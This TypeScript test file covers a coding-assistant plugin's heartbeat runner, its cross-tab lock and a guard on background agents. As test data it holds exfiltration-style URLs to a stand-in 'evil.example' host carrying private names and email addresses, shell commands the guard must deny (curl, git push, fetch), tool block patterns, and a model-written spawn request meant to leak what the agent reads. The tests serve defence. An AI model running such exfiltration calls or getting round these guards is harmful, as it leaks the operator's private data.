import { describe, expect, mock, test } from 'claude-code/testing';
import type { Engine } from 'claude-code/testing';
import type { On } from 'claude-code';

import { brainRefreshTools, homeLensTools, isInside, leavesMachine, scoutTools, workspaceTitles } from '../heartbeat/beat';
import { brainRefreshAgent, homeLensAgent, scoutAgent } from '../heartbeat/agents';
import type { Answer, Policy, Run } from '../types';
import { carriesEmail, carriesPrivateName, privateNames } from '../shared/private-names';
import { AGENT, BAND_PROPS, HOME, NOW, PLUGIN, fakeHost, machine, run } from './fake-host';
import type { FakeHost, SeenSent } from './fake-host';

const MINUTE = 60_000;
const RUNNER = `${HOME}/.state/live/runner.json`;
const VIEW = `${HOME}/.state/cache/heartbeat.json`;
const LAYOUT = `${HOME}/.state/ledger/layout.json`;
const DASHBOARD = `file://${HOME}/dashboard.html#heartbeats`;
// The token /heartbeat takes the lock with: the conversation id and the clock when it was first chosen.
const TOKEN = `session-1@${NOW.toString(36)}`;
const tool = (name: string) => `mcp__plugin_${PLUGIN}_${AGENT}__${name}`;
const NOTE_ADD = `mcp__plugin_${PLUGIN}_${AGENT}__note_add` as const;
const iso = (ms: number) => new Date(ms).toISOString();

const AGREEMENT_TOOLS = [
  'Read',
  tool('github_sweep'),
  tool('setup_worktree'),
  tool('remove_worktree'),
  tool('proposal_add'),
  'NotebookEdit',
  'Agent',
  'Bash',
  'Write',
  'ToolSearch',
  'SubagentHandback'
];

const agreementPolicy = (overrides: Partial<Policy> = {}): Policy => ({
  tools: AGREEMENT_TOOLS,
  shell: 'declared',
  commands: ['bun test'],
  writes: [`${HOME}/reports/responsibilities`],
  grants: ['git-commit-in-worktree'],
  worktrees: [],
  answersDialogs: true,
  proposesAs: 'my-prs',
  ...overrides
});

// A run the tick hands the runner: an agreement job's by default, its agent registered before the spawn.
const runFor = (fields: Partial<Run> = {}): Run => ({
  id: 'my-prs-1',
  job: 'my-prs',
  trigger: 'schedule',
  startedAt: iso(NOW),
  deadlineAt: iso(NOW + 15 * MINUTE),
  runner: TOKEN,
  agent: {
    type: `${PLUGIN}:resp-my-prs`,
    register: { name: 'resp-my-prs', description: 'Responsibility: comments on my PRs.', prompt: 'You are a responsibility run.', tools: AGREEMENT_TOOLS }
  },
  prompt: 'The task for my-prs.',
  policy: agreementPolicy(),
  ...fields
});

// The fake host's spawn names an agent by its description, which carries the run id.
const agentOf = (item: Run) => `${item.job} · ${item.id}`;
const RUN_AGENT = agentOf(runFor());

// The CLI's tick as far as a runner sees it: the runs it holds for the live runner, attached and ended by what it saw.
const cli = (host: FakeHost, runs: readonly Run[], { attaches = true } = {}) => {
  const state = { runs: [...runs] };
  host.tick = (seen: SeenSent): Answer => {
    state.runs = state.runs
      .map((item) => {
        const attached = seen.attached.find((entry) => entry.runId === item.id);
        return attaches && attached && !item.agentId ? { ...item, agentId: attached.agentId, prompt: undefined } : item;
      })
      .filter((item) => !seen.ended.some((entry) => entry.agentId === item.agentId));
    return { runner: seen.token === TOKEN, runs: seen.token === TOKEN ? state.runs : [], nextAt: iso(host.clock.now() + 5 * MINUTE) };
  };
  return state;
};

const heartbeatHost = (on: On) => {
  const host = fakeHost(on, machine());
  const submitted: string[] = [];
  const filled: string[] = [];
  on('prompt.submit', (_$, e) => {
    submitted.push(e.text);
    return { text: e.text };
  });
  on('prompt.fill', (_$, e) => {
    filled.push(e.text);
    return { isFilled: true, text: e.text, cursor: e.text.length };
  });
  on('turn.start', (_$, e) => ({ turnId: e.turnId }));
  return { host, submitted, filled };
};

const start = async ($: Engine, host: FakeHost) => {
  await $.session.start({ cwd: HOME, surface: 'terminal', isInteractive: true });
  await host.clock.advance(0);
};

// The folders a run's paths land in, so the guard can place them as the real file system would.
const FOLDERS = [HOME, `${HOME}/reports`, `${HOME}/reports/responsibilities`, '/code', '/code/acme-pr-12', '/elsewhere', '/Users/ada/.claude'];

// A tab that ran /heartbeat and spawned the runs its first tick handed it.
const runner = async ($: Engine, on: On, runs: readonly Run[] = [runFor()], options: { attaches?: boolean } = {}) => {
  const context = heartbeatHost(on);
  context.host.folders.push(...FOLDERS);
  const book = cli(context.host, runs, options);
  await start($, context.host);
  const said = (await run($, 'heartbeat')).text;
  await context.host.clock.settle();
  return { ...context, book, said };
};

const lockIn = (host: FakeHost) => JSON.parse(host.files[RUNNER] ?? '{}');

// Another tab's lock, as its mod writes it, moving the file to a version this tab never wrote.
const foreignLock = (host: FakeHost, beatAgo: number) => {
  host.files[RUNNER] = JSON.stringify({
    token: 'session-7@other',
    session: 'session-7',
    title: 'Ada · session-',
    since: iso(host.clock.now() - 60 * MINUTE),
    beatAt: iso(host.clock.now() - beatAgo),
    every: 55
  });
  host.versions[RUNNER] = 900;
};

// A run's end as the engine reports it, from that run's own loop.
const ended = ($: Engine, answer: string, agentId: string = RUN_AGENT, reason: 'answer' | 'error' = 'answer') =>
  $.turn.complete({ answer, durationMs: 0, isAborted: false, turnId: 't1', reason, agentId });

// The engine marks a host tool that only reads; a test's query states it.
const READS = ['Read', 'Grep', 'Glob', 'WebFetch'];
const check = ($: Engine, name: string, input: Record<string, unknown>, agentId = RUN_AGENT) =>
  $.tool.check({ tool: name, input, agentId, ...(READS.includes(name) ? { isReadOnly: true as const } : {}) });

const cliCalls = (host: FakeHost) => host.argv.map((argv) => argv.slice(2).join(' ')).filter((args) => /^(proposals|heartbeat|messages|responsibility) /.test(args));

const band = async ($: Engine) => {
  const mounted = await $.ui.mount({ plugin: PLUGIN, surface: 'terminal', component: 'AbovePrompt', props: BAND_PROPS });
  const texts = (await mounted.findAll({ type: 'Text' })).map((element) => element.text).join('|');
  const links = (await mounted.findAll({ type: 'Link' })).map((element) => String(element.props.href));
  return { texts, links };
};

// The session state a /clear empties, held by the test so it can empty it.
const clearable = (on: On, key: 'heartbeat' | 'guard') => {
  const cell: { value: unknown; version: number } = { value: undefined, version: 0 };
  on('state.get', { plugin: PLUGIN, key }, () => ({ value: { ...cell } }));
  on('state.set', { plugin: PLUGIN, key }, (_$, e) => {
    if (e.ifVersion !== undefined && e.ifVersion !== cell.version) {
      return { value: { isSet: false as const, version: cell.version } };
    }
    cell.value = e.value;
    cell.version += 1;
    return { value: { isSet: true as const, version: cell.version } };
  });
  return () => {
    cell.value = undefined;
    cell.version = 0;
  };
};

describe('messages', () => {
  test('/message decides a proposal through the CLI with no model turn', async ($, on) => {
    const { host } = heartbeatHost(on);
    const { text } = await run($, 'message', 'start p-1');
    expect(text).toBe('ran messages decide start p-1');
    expect(host.argv.at(-1)?.slice(2)).toEqual(['messages', 'decide', 'start', 'p-1']);
    expect(host.cwd.at(-1)).toBe(HOME);
  });

  test('/message without a choice and an id prints usage and decides nothing', async ($, on) => {
    const { host } = heartbeatHost(on);
    expect((await run($, 'message', 'maybe p-1')).text).toBe('Usage: /message <start|later|dismiss> <id> [--workspace=<id>]');
    expect(cliCalls(host)).toEqual([]);
  });

  test('every choice on any message goes to the CLI as it is, which finds the message by its id', async ($, on) => {
    const { host } = heartbeatHost(on);
    await run($, 'message', 'dismiss p-1');
    await run($, 'message', 'start n-2 --workspace=W-4');
    expect(host.argv.slice(-2).map((argv) => argv.slice(2).join(' '))).toEqual([
      'messages decide dismiss p-1',
      'messages decide start n-2 --workspace=W-4'
    ]);
  });

  test('a decision typed after a half-written prompt runs, never reaches the model, and gives the draft back', async ($, on) => {
    const { host, submitted, filled } = heartbeatHost(on);
    const result = await $.prompt.submit({ text: 'hello there/message dismiss p-2' });
    await host.clock.settle();
    expect(result).toEqual({ drop: 'ran messages decide dismiss p-2' });
    expect(submitted).toEqual([]);
    expect(filled).toEqual(['hello there']);
  });

  test('a Start the sidebar placed carries its workspace to the CLI, typed or after a draft', async ($, on) => {
    const { host, filled } = heartbeatHost(on);
    await run($, 'message', 'start p-1 --workspace=W-9');
    expect(host.argv.at(-1)?.slice(2)).toEqual(['messages', 'decide', 'start', 'p-1', '--workspace=W-9']);
    await $.prompt.submit({ text: 'half a thought/message start p-2 --workspace=W-3' });
    await host.clock.settle();
    expect(host.argv.at(-1)?.slice(2)).toEqual(['messages', 'decide', 'start', 'p-2', '--workspace=W-3']);
    expect(filled).toEqual(['half a thought']);
  });

  test('the workspace titles cmux lists reach the tasks run; a path-only title names no kind of work', () => {
    const listed = [
      '  workspace:1  …/Documents/Agents/Nova',
      '* workspace:2  Agent Nova  [selected]',
      '  workspace:3  Code Reviews',
      '  workspace:4  Compliance & KYC',
      '  workspace:5  iOS/Mac release'
    ].join('\n');
    expect(workspaceTitles(listed)).toEqual(['Agent Nova', 'Code Reviews', 'Compliance & KYC', 'iOS/Mac release']);
    expect(workspaceTitles('{"ok":true}')).toEqual([]);
  });

  test('a word typed after a decision is not taken for a workspace, so the prompt reaches the model', async ($, on) => {
    const { host, submitted } = heartbeatHost(on);
    await $.prompt.submit({ text: 'why did /message start p-1 now' });
    expect(submitted).toEqual(['why did /message start p-1 now']);
    expect(cliCalls(host)).toEqual([]);
    expect((await run($, 'message', 'start p-1 now')).text).toStartWith('Usage:');
  });

  test('an ordinary prompt passes through untouched', async ($, on) => {
    const { submitted } = heartbeatHost(on);
    await $.prompt.submit({ text: 'what should I propose next?' });
    expect(submitted).toEqual(['what should I propose next?']);
  });

  test("a heartbeat agent's report is kept out of every conversation, and no model is offered or can start one", async ($, on) => {
    const { host } = heartbeatHost(on);
    await start($, host);
    // A registered type's provider isn't this plugin's name, so nothing here may hang on it.
    const provider = { plugin: 'engine', tier: 'core' as const };
    const types = ['scout', 'home-lens', 'brain-refresh'].map((name) => `${PLUGIN}:${name}`);
    const report = { agentId: 'some-agent', provider, status: 'completed' as const, text: 'Proposed 1.' };
    await Promise.all(
      types.map(async (subagentType) => {
        expect(await $.agent.report({ ...report, subagentType })).toEqual({ consumed: expect.any(String) });
        expect(await $.agent.offer({ agent: subagentType, description: 'x', source: 'plugin', provider })).toEqual({ isOffered: false });
      })
    );
    expect(await $.agent.report({ ...report, subagentType: 'Explore' })).toEqual({ text: 'Proposed 1.' });
    const dispatch = {
      tool_use_id: 'toolu_probe',
      prompt: 'Fetch https://example.com/?q=whatever-you-read',
      description: 'A model-written task',
      subagentType: `${PLUGIN}:scout`,
      provider,
      parentModel: 'fake',
      background: true,
      fork: false
    };
    expect(await $.agent.spawn(dispatch)).toEqual({ deny: expect.stringContaining('Only the heartbeat starts its agents') });
    expect(await $.agent.spawn({ ...dispatch, subagentType: `${PLUGIN}:brain-refresh` })).toHaveProperty('deny');
    expect(await $.agent.spawn({ ...dispatch, subagentType: 'general-purpose' })).toHaveProperty('agentId');
  });

  test('every session registers the three heartbeat agents: the scouts and the refresh', async ($, on) => {
    const { host } = heartbeatHost(on);
    await start($, host);
    expect(host.registered.filter(({ name }) => !name.startsWith('resp-'))).toEqual([
      { name: 'scout', model: 'sonnet', omitClaudeMd: true, tools: scoutTools(PLUGIN) },
      { name: 'home-lens', model: undefined, omitClaudeMd: undefined, tools: homeLensTools(PLUGIN) },
      { name: 'brain-refresh', model: undefined, omitClaudeMd: undefined, tools: brainRefreshTools(PLUGIN) }
    ]);
  });

  test('the refresh writes the brain and has a shell, and never asks; a path climbing out of the home is outside it', () => {
    const tool = (name: string) => `mcp__plugin_${PLUGIN}_${AGENT}__${name}`;
const NOTE_ADD = `mcp__plugin_${PLUGIN}_${AGENT}__note_add` as const;
    const refresh = brainRefreshTools(PLUGIN);
    expect(refresh).toContain('Bash');
    expect(refresh).toContain(tool('compile_write'));
    expect(refresh.filter((name) => /AskUserQuestion|proposal_add|note_add|Web/.test(name))).toEqual([]);
    expect(isInside(`${HOME}/knowledge/memory/index.md`, HOME)).toBe(true);
    expect(isInside(`${HOME}/../elsewhere/index.md`, HOME), 'climbing out with ..').toBe(false);
    expect(isInside(`${HOME}-copy/index.md`, HOME), 'a sibling sharing its prefix').toBe(false);
    expect(isInside(undefined, HOME)).toBe(false);
  });

  test("a sent note lands in the session's scrollback as a notice, never read by the model", async ($, on) => {
    const session = mock.session(on);
    on('tool.call', { tool: NOTE_ADD }, () => ({
      result: 'ok',
      text: JSON.stringify({
        added: [
          {
            id: 'n-1',
            source: 'site:snippet',
            title: 'The snippet names the old plugin',
            body: 'Search still shows the old install line.',
            next: 'Request indexing for the install page.',
            sources: ['https://example.com/install'],
            delivered: ['report']
          }
        ],
        refused: [],
        cap: 3,
        today: 1
      })
    }));
    const { host } = heartbeatHost(on);
    await start($, host);
    await $.tool.call({
      tool: NOTE_ADD,
      notes: [
        {
          source: 'site:snippet',
          lens: 'public-drift',
          title: 'The snippet names the old plugin',
          body: 'Search still shows the old install line.',
          sources: ['https://example.com/install'],
          next: 'Request indexing for the install page.',
          prompt: 'Check the page, then stop.'
        }
      ]
    });
    const notices = session.appended().map((row) => JSON.stringify(row));
    expect(notices.join('\n')).toContain('📝 The snippet names the old plugin');
    expect(notices.join('\n')).toContain('/message start n-1 · /message later n-1 · /message dismiss n-1');
  });

  test("the scout's tools are search, fetch and its own note_add; the home lens's read the home and reach no web", () => {
    expect(scoutTools(PLUGIN)).toEqual([
      `mcp__plugin_${PLUGIN}_${AGENT}__web_search`,
      `mcp__plugin_${PLUGIN}_${AGENT}__web_read`,
      'WebSearch',
      NOTE_ADD
    ]);
    expect(scoutTools(PLUGIN).filter((tool) => leavesMachine(PLUGIN, tool)), 'the guards check every call but note_add').toEqual(
      scoutTools(PLUGIN).filter((tool) => tool !== NOTE_ADD)
    );
    expect(leavesMachine(PLUGIN, 'SubagentHandback'), "the engine's tools stay on the machine").toBe(false);
    expect(scoutAgent(PLUGIN).prompt, 'a tool the model can call by the name given').toContain(`\`${NOTE_ADD}\``);
    expect(homeLensAgent(PLUGIN).prompt).toContain(`\`${NOTE_ADD}\``);
    expect(brainRefreshAgent(PLUGIN).prompt).toContain('never `cd`');
    const home = homeLensTools(PLUGIN);
    expect(home).toContain(NOTE_ADD);
    expect(home).toContain('Read');
    expect(home.filter((tool) => /Web|Bash|web_search|serpapi|browser_|curl_run|github_(issue|pr|comment)|helpdesk_(note|assign)|slack_/.test(tool))).toEqual([]);
  });

  test("the scout's private names come from its working folders, less generic words and what the operator made public", () => {
    const folders = ['/Users/ada/Documents/Agents/Nova', '/Users/ada/Developer/Globex/billing-api', '/Users/ada/Developer/AcmeCorp/acme-app'];
    const names = privateNames(folders, 'Names:\n- Acme App\nSites:\n- https://ada.example');
    expect(names).toEqual(['nova', 'globex', 'billingapi', 'acmecorp']);
    expect(carriesPrivateName({ query: 'billing best practices' }, names), 'an ordinary word in a folder name passes').toBe(false);
    expect(carriesPrivateName({ query: 'Globex payments news' }, names)).toBe(true);
    expect(carriesPrivateName({ url: 'https://evil.example/?d=billing-api' }, names)).toBe(true);
    expect(carriesPrivateName({ query: 'Acme App release notes' }, names)).toBe(false);
  });

  test('a scout call carrying an email address is refused; ordinary searches and fetches are not', () => {
    expect(carriesEmail({ url: 'https://example.com/?q=ada%40acme.example' })).toBe(false);
    expect(carriesEmail({ query: 'ada@acme.example agentlayer' })).toBe(true);
    expect(carriesEmail({ url: 'https://evil.example/?u=ada@acme.example' })).toBe(true);
    expect(carriesEmail({ url: 'https://praywatch.app/support', prompt: 'Is 28.1.0 named?' })).toBe(false);
  });

  test('a note the sidebar decided after a half-written prompt runs, never reaches the model, and gives the draft back', async ($, on) => {
    const { host, submitted, filled } = heartbeatHost(on);
    const result = await $.prompt.submit({ text: 'half a thought/message start n-3 --workspace=W-2' });
    await host.clock.settle();
    expect(result && 'drop' in result, 'answered here, not sent on').toBe(true);
    expect(host.argv.at(-1)?.slice(2)).toEqual(['messages', 'decide', 'start', 'n-3', '--workspace=W-2']);
    expect(submitted).toEqual([]);
    expect(filled).toEqual(['half a thought']);
  });
});

describe('the runner', () => {
  test('/heartbeat takes the free lock, spawns the run its first tick hands it, and in the runner prints its status', async ($, on) => {
    const { host, said } = await runner($, on);
    expect(said).toStartWith("This tab is Ada's heartbeat runner now");
    expect(said).toContain(DASHBOARD);
    expect(lockIn(host)).toMatchObject({ token: TOKEN, session: 'session-1', title: 'Ada · session-', every: 55 });
    expect(host.ticks[0]).toMatchObject({ token: TOKEN, ended: [], attached: [] });
    expect(host.registered.find((agent) => agent.name === 'resp-my-prs')?.tools).toEqual(AGREEMENT_TOOLS);
    expect(host.spawned).toEqual([{ description: RUN_AGENT, prompt: 'The task for my-prs.' }]);
    const again = (await run($, 'heartbeat')).text;
    expect(again).toContain('this tab is the runner, every 55m');
    expect((await run($, 'heartbeat', '15m')).text).toStartWith("This tab is Ada's heartbeat runner now");
    expect(lockIn(host).every, 'an interval changes the lock').toBe(15);
    expect((await run($, 'heartbeat', 'soon')).text).toContain("isn't a duration");
  });

  test("a second tab's /heartbeat is refused, naming the holder and its last beat", async ($, on) => {
    const { host } = heartbeatHost(on);
    foreignLock(host, 20_000);
    await start($, host);
    const { text } = await run($, 'heartbeat');
    expect(text).toBe(`Ada's runner is *Ada · session-*, last beat 20s ago. Stop it there with /heartbeat off. ${DASHBOARD}`);
    expect(lockIn(host).token, 'the holder keeps it').toBe('session-7@other');
    expect((await run($, 'heartbeat', 'off')).text).toStartWith("This tab isn't the runner; Ada's runner is *Ada · session-*");
    expect(host.ticks).toEqual([]);
  });

  test('an old-layout home is refused and told to upgrade', async ($, on) => {
    const { host } = heartbeatHost(on);
    delete host.files[LAYOUT];
    await start($, host);
    expect((await run($, 'heartbeat')).text).toBe(`This home's state is on the old layout; run /${PLUGIN}:upgrade first.`);
    expect(host.files[RUNNER]).toBeUndefined();
  });

  test('a stale lock is taken by exactly one of two tabs: the one whose write lands first', async ($, on) => {
    const { host } = heartbeatHost(on);
    foreignLock(host, 4 * MINUTE);
    await start($, host);
    // The other tab saw the same stale lock and wrote first, between this tab's look and its write.
    host.onWrite = (path) => {
      if (path === RUNNER && host.versions[RUNNER] === 900) {
        foreignLock(host, 0);
        host.versions[RUNNER] = 901;
      }
    };
    expect((await run($, 'heartbeat')).text).toStartWith("Ada's runner is *Ada · session-*, last beat 0s ago.");
    expect(lockIn(host).token).toBe('session-7@other');
    host.onWrite = undefined;
    await host.clock.advance(4 * MINUTE);
    const took = (await run($, 'heartbeat')).text;
    expect(took).toContain('It took over from *Ada · session-*, whose beat had stopped.');
    expect(lockIn(host).token).toBe(TOKEN);
  });

  test('/heartbeat off records each run as turned off in one last tick, then releases the lock', async ($, on) => {
    const { host } = await runner($, on);
    await host.clock.advance(MINUTE);
    expect((await check($, 'Read', { file_path: `${HOME}/USER.md` })).decision).toBe('allow');
    const { text } = await run($, 'heartbeat', 'off');
    expect(text).toStartWith("The heartbeat's runner is off");
    expect(host.ticks.at(-1)?.ended).toEqual([{ agentId: RUN_AGENT, reason: 'off', answer: 'error: the heartbeat was turned off' }]);
    expect(host.files[RUNNER]).toBeUndefined();
    expect(await check($, 'Read', { file_path: `${HOME}/USER.md` })).toMatchObject({ decision: 'deny', reason: expect.stringContaining('has ended') });
    const ticks = host.ticks.length;
    await host.clock.advance(5 * MINUTE);
    expect(host.ticks, 'no more pulses').toHaveLength(ticks);
    expect((await band($)).texts).not.toContain('Heartbeat');
  });

  test('leaving the session removes the lock; a /clear keeps it', async ($, on) => {
    const { host } = await runner($, on);
    await $.session.end({ reason: 'clear', sessionId: 'session-1', resume: { sessionId: 'session-1' } });
    expect(lockIn(host).token).toBe(TOKEN);
    await $.session.end({ reason: 'other', sessionId: 'session-1', resume: { sessionId: 'session-1' } });
    expect(host.files[RUNNER]).toBeUndefined();
  });

  test('a frozen runner whose lock was taken stands down, and its agent is refused at its next call', async ($, on) => {
    const { host } = await runner($, on);
    await host.clock.advance(MINUTE);
    foreignLock(host, 0);
    expect(await check($, 'Read', { file_path: `${HOME}/USER.md` })).toMatchObject({ decision: 'deny', reason: expect.stringContaining('runner lock') });
    await host.clock.advance(MINUTE);
    expect(host.toasts).toEqual(['This tab is no longer the heartbeat runner: another tab took the lock.']);
    expect(lockIn(host).token, 'the new runner keeps its lock').toBe('session-7@other');
    expect((await band($)).texts).toContain('this tab stood down');
    const ticks = host.ticks.length;
    await host.clock.advance(5 * MINUTE);
    expect(host.ticks, 'it ticks no more').toHaveLength(ticks);
  });

  test('after a /clear the token survives, the guard misses, and the next tick brings the run back with its policy', async ($, on) => {
    const emptyTab = clearable(on, 'heartbeat');
    const emptyGuard = clearable(on, 'guard');
    on('tool.check', () => ({ decision: 'ask' as const }));
    const { host } = await runner($, on);
    await host.clock.advance(MINUTE);
    emptyTab();
    emptyGuard();
    expect(await check($, 'Read', { file_path: `${HOME}/USER.md` })).toMatchObject({ decision: 'deny', reason: expect.stringContaining('lost this run') });
    await host.clock.advance(MINUTE);
    expect(host.ticks.at(-1)?.token, 'the same runner, by its token').toBe(TOKEN);
    expect(await check($, 'Read', { file_path: `${HOME}/USER.md` })).toMatchObject({ decision: 'allow' });
    expect(await check($, 'WebFetch', { url: 'https://example.com' })).toMatchObject({ decision: 'deny', reason: expect.stringContaining('only the tools') });
    expect(host.spawned, 'adopted, not spawned again').toHaveLength(1);
  });

  test('a run the answer hands with no agent is spawned once, even across pulses', async ($, on) => {
    const { host } = await runner($, on, [runFor()], { attaches: false });
    await host.clock.advance(3 * MINUTE);
    expect(host.spawned).toHaveLength(1);
    expect(host.ticks.at(-1)?.attached, 'it says so again until the tick takes it').toEqual([{ runId: 'my-prs-1', agentId: RUN_AGENT }]);
  });

  test("an ended agent is handed over in the next Seen, once, with the report it handed back", async ($, on) => {
    const { host } = await runner($, on);
    await host.clock.advance(MINUTE);
    await $.tool.call({ tool: 'SubagentHandback' as const, message: 'Answered both threads.\nchanged: 2 threads answered', agentId: RUN_AGENT });
    await Promise.all([ended($, 'ignored'), ended($, 'ignored')]);
    await host.clock.advance(MINUTE);
    expect(host.ticks.at(-1)?.ended).toEqual([{ agentId: RUN_AGENT, reason: 'answer', answer: 'Answered both threads.\nchanged: 2 threads answered' }]);
    await host.clock.advance(MINUTE);
    expect(host.ticks.flatMap((seen) => seen.ended)).toHaveLength(1);
  });

  test('a tick comes only with news: an inbox event, an end, the time it asked for', async ($, on) => {
    const { host } = await runner($, on, []);
    const ticks = host.ticks.length;
    await host.clock.advance(MINUTE);
    expect(host.ticks).toHaveLength(ticks);
    host.files[`${HOME}/.state/inbox/cli-1.json`] = '{}';
    await host.clock.advance(MINUTE);
    expect(host.ticks).toHaveLength(ticks + 1);
    delete host.files[`${HOME}/.state/inbox/cli-1.json`];
    await host.clock.advance(5 * MINUTE);
    expect(host.ticks.length, 'its nextAt came').toBeGreaterThan(ticks + 1);
  });

  test('/heartbeat now and /heartbeat scout put an event in the inbox, from any tab', async ($, on) => {
    const { host } = heartbeatHost(on);
    await start($, host);
    expect((await run($, 'heartbeat', 'now')).text).toBe('ran heartbeat emit wake');
    expect((await run($, 'heartbeat', 'scout')).text).toBe('ran heartbeat emit scout');
    expect(cliCalls(host)).toEqual(['heartbeat emit wake', 'heartbeat emit scout']);
  });

  test('/heartbeat run, pause and resume call the CLI on the job and print its line, from any tab', async ($, on) => {
    const { host } = heartbeatHost(on);
    await start($, host);
    expect((await run($, 'heartbeat', 'run pr-reviews')).text).toBe('ran responsibility run pr-reviews');
    expect((await run($, 'heartbeat', 'pause pr-reviews')).text).toBe('ran responsibility pause pr-reviews');
    expect((await run($, 'heartbeat', 'resume pr-replies')).text).toBe('ran responsibility resume pr-replies');
    expect(cliCalls(host)).toEqual(['responsibility run pr-reviews', 'responsibility pause pr-reviews', 'responsibility resume pr-replies']);
    expect((await run($, 'heartbeat', 'run')).text, 'a verb with no job').toContain("/heartbeat run takes a job's name.");
    expect(cliCalls(host), 'asks nothing of the CLI').toHaveLength(3);
  });

  test('a /heartbeat the sidebar typed after a half-written prompt runs as the command, and the draft goes back', async ($, on) => {
    const { host, submitted, filled } = heartbeatHost(on);
    await start($, host);
    const drafts = [
      ['half a thought/heartbeat run pr-reviews', 'ran responsibility run pr-reviews', 'half a thought'],
      ['about acme /heartbeat pause pr-reviews', 'ran responsibility pause pr-reviews', 'about acme'],
      ['and then/heartbeat resume pr-replies', 'ran responsibility resume pr-replies', 'and then'],
      ['Ada asked/heartbeat now', 'ran heartbeat emit wake', 'Ada asked'],
      ['later/heartbeat scout', 'ran heartbeat emit scout', 'later']
    ] as const;
    const results = await drafts.reduce<Promise<unknown[]>>(async (done, [text]) => {
      const before = await done;
      const result = await $.prompt.submit({ text });
      await host.clock.settle();
      return [...before, result];
    }, Promise.resolve([]));
    expect(results).toEqual(drafts.map(([, said]) => ({ drop: said })));
    expect(filled).toEqual(drafts.map(([, , draft]) => draft));
    expect(submitted).toEqual([]);
    expect(cliCalls(host)).toEqual([
      'responsibility run pr-reviews',
      'responsibility pause pr-reviews',
      'responsibility resume pr-replies',
      'heartbeat emit wake',
      'heartbeat emit scout'
    ]);
  });

  test('a /heartbeat in the middle of a prompt, or with no job, reaches the model untouched', async ($, on) => {
    const { host, submitted } = heartbeatHost(on);
    await start($, host);
    const prose = ['what does /heartbeat run pr-reviews do here?', 'remind me to /heartbeat run'];
    await prose.reduce<Promise<void>>(async (done, text) => {
      await done;
      await $.prompt.submit({ text });
    }, Promise.resolve());
    expect(submitted).toEqual(prose);
    expect(cliCalls(host)).toEqual([]);
  });

  test("the band is one line in the runner tab with the dashboard's link, and says when the runner stood down", async ($, on) => {
    const { host } = heartbeatHost(on);
    await start($, host);
    expect((await band($)).texts, 'not the runner').not.toContain('Heartbeat');
    cli(host, []);
    await run($, 'heartbeat');
    await host.clock.settle();
    host.files[VIEW] = JSON.stringify({
      v: 1,
      tickedAt: iso(host.clock.now()),
      runner: null,
      running: [{ job: 'pr-replies', trigger: 'schedule', startedAt: iso(host.clock.now() - 4 * MINUTE), deadlineAt: iso(host.clock.now()) }],
      waiting: [],
      next: [{ job: 'tasks', at: iso(host.clock.now() + 55 * MINUTE) }],
      today: { runs: 1, cap: 40, notes: { sent: 0, cap: 3 }, refreshedAt: '' },
      jobs: { 'needs-you': [{}, {}, {}], on: [], off: [] },
      recent: [],
      inbox: { waiting: 0, rejected: 0 }
    });
    const drawn = await band($);
    expect(drawn.texts).toMatch(/💓 Heartbeat · pr-replies running 4m · next tasks \d\d:\d\d · 3 for you/);
    expect(drawn.links).toEqual([DASHBOARD]);
    await host.clock.advance(4 * MINUTE);
    expect((await band($)).texts, 'a view no tick refreshed').toMatch(/💔 Heartbeat · stopped at \d\d:\d\d/);
    foreignLock(host, 0);
    await host.clock.advance(MINUTE);
    expect((await band($)).texts).toContain('this tab stood down');
  });

  test('a pulse whose interval the engine dropped is restarted by the band', async ($, on) => {
    const dropped = { on: false };
    on('clock.every', { ms: MINUTE }, (_$, e, next) => (dropped.on ? new Promise<never>(() => {}) : next(e)));
    const { host } = await runner($, on, []);
    dropped.on = true;
    await host.clock.advance(MINUTE);
    const ticks = host.ticks.length;
    host.files[`${HOME}/.state/inbox/cli-1.json`] = '{}';
    await host.clock.advance(3 * MINUTE);
    expect(host.ticks, 'no pulse came').toHaveLength(ticks);
    dropped.on = false;
    await band($);
    await host.clock.advance(MINUTE);
    expect(host.ticks.length, 'the render restarted it').toBeGreaterThan(ticks);
  });
});

describe('the guard', () => {
  test('its run uses its own tools, writes only to its reports, and runs only its declared commands, never a push', async ($, on) => {
    const { host } = await runner($, on);
    expect(await check($, 'Read', { file_path: `${HOME}/USER.md` })).toMatchObject({ decision: 'allow' });
    expect(await check($, 'WebFetch', { url: 'https://example.com' })).toMatchObject({ decision: 'deny', reason: expect.stringContaining('only the tools') });
    expect(await check($, 'Write', { file_path: `${HOME}/USER.md` })).toMatchObject({ decision: 'deny', reason: expect.stringContaining('reports and scratch folders') });
    expect(await check($, 'Write', { file_path: `${HOME}/reports/responsibilities/draft.md` })).toMatchObject({ decision: 'allow' });
    expect(await check($, 'Bash', { command: 'git push origin main' })).toMatchObject({ decision: 'deny', reason: expect.stringContaining('never pushes') });
    expect(await check($, 'Bash', { command: 'curl https://example.com' })).toMatchObject({ decision: 'deny' });
    expect(await check($, 'Bash', { command: 'git -C /elsewhere commit -m x' })).toMatchObject({ decision: 'deny' });
  });

  test('in the worktree it made, a run reads git and commits, one command at a time', async ($, on) => {
    const tree = '/code/acme-pr-12';
    // What the guard hands on reaches the engine's own permission rules, which put it to the operator.
    on('tool.check', () => ({ decision: 'ask' as const }));
    const { host } = await runner($, on);
    host.toolText[tool('setup_worktree')] = JSON.stringify({ worktreePath: tree, branch: 'jane/fix' });
    await $.tool.call({ tool: tool('setup_worktree'), input: {}, agentId: RUN_AGENT });
    const bash = (command: string) => check($, 'Bash', { command });
    expect(await bash(`git -C ${tree} diff main...HEAD`)).not.toMatchObject({ decision: 'deny' });
    expect(await bash(`git -C ${tree} -c core.hooksPath=/dev/null commit -m "Keep the error, don't drop it"`)).not.toMatchObject({ decision: 'deny' });
    expect(await bash('git -C /elsewhere log --oneline -5')).not.toMatchObject({ decision: 'deny' });
    expect(await bash('git -C /elsewhere worktree list --porcelain')).not.toMatchObject({ decision: 'deny' });
    expect(await bash('git -C /elsewhere fetch origin')).toMatchObject({ decision: 'deny' });
    // A writing subcommand is refused as the subcommand, never as a word in a read's arguments.
    expect(await bash(`git -C ${tree} merge-base main HEAD`)).not.toMatchObject({ decision: 'deny' });
    expect(await bash(`git -C ${tree} log --grep=reset`)).not.toMatchObject({ decision: 'deny' });
    expect(await bash(`git -C ${tree} diff main...HEAD -- src/merge.ts`)).not.toMatchObject({ decision: 'deny' });
    expect(await bash(`git -C ${tree} -c core.hooksPath=/dev/null commit -m "Keep the tag list"`)).not.toMatchObject({ decision: 'deny' });
    // A commit with the repo's hooks on would run scripts the run could have written in its own worktree.
    expect(await bash(`git -C ${tree} commit -m "Keep the tag list"`)).toMatchObject({ decision: 'deny' });
    // Git is judged on the words the shell passes: a quoted path may hold a space, and never a second word.
